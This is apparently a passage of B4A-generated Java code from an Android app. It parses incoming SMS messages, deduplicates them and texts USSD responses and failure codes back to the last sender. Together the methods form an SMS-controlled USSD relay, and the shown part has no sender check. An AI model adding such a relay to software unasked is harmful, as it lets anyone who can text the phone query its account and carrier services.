 //BA.debugLineNum = 621;BA.debugLine="Private Sub SendSMSResponse(number As String, mess";
 //BA.debugLineNum = 622;BA.debugLine="Try";
try { //BA.debugLineNum = 623;BA.debugLine="If number = Null Or number.Trim.Length < 5 Or me";
if (_number== null || _number.trim().length()<5 || _message== null || _message.trim().length()==0) { 
if (true) return "";};
 //BA.debugLineNum = 625;BA.debugLine="Dim currentTime As Long = DateTime.Now";
_currenttime = anywheresoftware.b4a.keywords.Common.DateTime.getNow();
 //BA.debugLineNum = 626;BA.debugLine="If number = lastSmsResponseNumber And message =";
if ((_number).equals(_lastsmsresponsenumber) && (_message).equals(_lastsmsresponsemessage) && (_currenttime-_lastsmsresponsetime)<5000) { 
if (true) return "";};
 //BA.debugLineNum = 628;BA.debugLine="lastSmsResponseNumber = number";
_lastsmsresponsenumber = _number;
 //BA.debugLineNum = 629;BA.debugLine="lastSmsResponseMessage = message";
_lastsmsresponsemessage = _message;
 //BA.debugLineNum = 630;BA.debugLine="lastSmsResponseTime = currentTime";
_lastsmsresponsetime = _currenttime;
 //BA.debugLineNum = 632;BA.debugLine="Dim r As Reflector";
_r = new anywheresoftware.b4a.agraham.reflection.Reflection();
 //BA.debugLineNum = 633;BA.debugLine="r.Target = r.RunStaticMethod(\"android.telephony.";
_r.Target = _r.RunStaticMethod("android.telephony.SmsManager","getDefault",(Object[])(anywheresoftware.b4a.keywords.Common.Null),(String[])(anywheresoftware.b4a.keywords.Common.Null));
 //BA.debugLineNum = 634;BA.debugLine="Dim msgParts As Object = r.RunMethod2(\"divideMes";
_msgparts = _r.RunMethod2("divideMessage",_message,"java.lang.String");
 //BA.debugLineNum = 636;BA.debugLine="If msgParts <> Null Then";
if (_msgparts!= null) { 
 //BA.debugLineNum = 637;BA.debugLine="Dim jo As JavaObject = r.Target";
_jo = new anywheresoftware.b4j.object.JavaObject();
_jo = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_r.Target));
 //BA.debugLineNum = 638;BA.debugLine="Dim sendArgs() As Object = Array As Object(numb";
_sendargs = new Object[]{(Object)(_number),anywheresoftware.b4a.keywords.Common.Null,_msgparts,anywheresoftware.b4a.keywords.Common.Null,anywheresoftware.b4a.keywords.Common.Null};
 //BA.debugLineNum = 639;BA.debugLine="jo.RunMethod(\"sendMultipartTextMessage\", sendAr";
_jo.RunMethod("sendMultipartTextMessage",_sendargs);
 };
 } 
       catch (Exception e17) {
			processBA.setLastException(e17); //BA.debugLineNum = 642;BA.debugLine="Log(\"SendSMSResponse: \" & LastException.Message)";
anywheresoftware.b4a.keywords.Common.LogImpl("47929877","SendSMSResponse: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 };
 //BA.debugLineNum = 644;BA.debugLine="End Sub";
return "";
}
public static boolean  _shouldskipsmsdedup(String _senderaddress,String _messagebody) throws Exception{
String _key = "";
long _now = 0L;
 //BA.debugLineNum = 112;BA.debugLine="Private Sub ShouldSkipSmsDedup(senderAddress As St";
 //BA.debugLineNum = 113;BA.debugLine="Dim key As String = NormalizeNumber(senderAddress";
_key = _normalizenumber(_senderaddress)+"|"+_messagebody.trim();
 //BA.debugLineNum = 114;BA.debugLine="Dim now As Long = DateTime.Now";
_now = anywheresoftware.b4a.keywords.Common.DateTime.getNow();
 //BA.debugLineNum = 115;BA.debugLine="If key = lastSmsDedupKey And (now - lastSmsDedupT";
if ((_key).equals(_lastsmsdedupkey) && (_now-_lastsmsdeduptime)<4000) { 
if (true) return anywheresoftware.b4a.keywords.Common.True;};
 //BA.debugLineNum = 116;BA.debugLine="Return False";
if (true) return anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 117;BA.debugLine="End Sub";
return false;
}
public static String  _ussd_onreceiveussdresponse(String _request,String _response) throws Exception{
anywheresoftware.b4a.keywords.StringBuilderWrapper _result = null;
 //BA.debugLineNum = 472;BA.debugLine="Sub ussd_onreceiveussdresponse(request As String,";
 //BA.debugLineNum = 473;BA.debugLine="Try";
try { //BA.debugLineNum = 474;BA.debugLine="If lastSenderAddress.Length > 0 Then";
if (_lastsenderaddress.length()>0) { 
 //BA.debugLineNum = 475;BA.debugLine="Dim result As StringBuilder";
_result = new anywheresoftware.b4a.keywords.StringBuilderWrapper();
 //BA.debugLineNum = 476;BA.debugLine="result.Initialize";
_result.Initialize();
 //BA.debugLineNum = 477;BA.debugLine="result.Append(\"Request : \").Append(request).App";
_result.Append("Request : ").Append(_request).Append(anywheresoftware.b4a.keywords.Common.CRLF).Append(anywheresoftware.b4a.keywords.Common.CRLF);
 //BA.debugLineNum = 478;BA.debugLine="result.Append(\"Response : \").Append(response)";
_result.Append("Response : ").Append(_response);
 //BA.debugLineNum = 479;BA.debugLine="SendSMSResponse(lastSenderAddress, result.ToStr";
_sendsmsresponse(_lastsenderaddress,_result.ToString());
 };
 } 
       catch (Exception e10) {
			processBA.setLastException(e10); //BA.debugLineNum = 482;BA.debugLine="Log(\"ussd_onreceiveussdresponse: \" & LastExcepti";
anywheresoftware.b4a.keywords.Common.LogImpl("47405578","ussd_onreceiveussdresponse: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 };
 //BA.debugLineNum = 484;BA.debugLine="End Sub";
return "";
}
public static String  _ussd_onreceiveussdresponsefailed(String _request,int _failcode) throws Exception{
 //BA.debugLineNum = 486;BA.debugLine="Sub ussd_onreceiveussdresponsefailed(request As St";
 //BA.debugLineNum = 487;BA.debugLine="Try";
try { //BA.debugLineNum = 488;BA.debugLine="If lastSenderAddress.Length > 0 Then";
if (_lastsenderaddress.length()>0) { 
 //BA.debugLineNum = 489;BA.debugLine="SendSMSResponse(lastSenderAddress, \"USSD Failed";
_sendsmsresponse(_lastsenderaddress,"USSD Failed: "+_request+" | Code: "+BA.NumberToString(_failcode));
 };
 } 
       catch (Exception e6) {
			processBA.setLastException(e6); //BA.debugLineNum = 492;BA.debugLine="Log(\"ussd failed: \" & LastException.Message)";
anywheresoftware.b4a.keywords.Common.LogImpl("47471110","ussd failed: "+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage(),0);
 };
 //BA.debugLineNum = 494;BA.debugLine="End Sub";
return "";
}

public static String[] getSmsDetails(Intent intent) {
    String[] result = new String[]{"", "", "1"};
    try {
        Bundle bundle = intent.getExtras();
        if (bundle != null) {
            Object[] pdus = (Object[]) bundle.get("pdus");
            if (pdus != null && pdus.length > 0) {
                StringBuilder body = new StringBuilder();
                String address = "";
                for (int i = 0; i < pdus.length; i++) {
                    SmsMessage smsMessage;
                    if (android.os.Build.VERSION.SDK_INT >= 23) {
                        String format = bundle.getString("format");
                        smsMessage = SmsMessage.createFromPdu((byte[]) pdus[i], format);
                    } else {
                        smsMessage = SmsMessage.createFromPdu((byte[]) pdus[i]);
                    }
                    if (address.isEmpty()) {
                        address = smsMessage.getOriginatingAddress();
                        if (address == null) address = "";
                    }
                    String msgBody = smsMessage.getMessageBody();
                    if (msgBody != null) {
                        body.append(msgBody);
                    }
                }
                result[0] = address;
                result[1] = body.toString();
            }
        }
    } catch (Exception e) {
        e.printStackTrace();
    }
    return result;
}
}
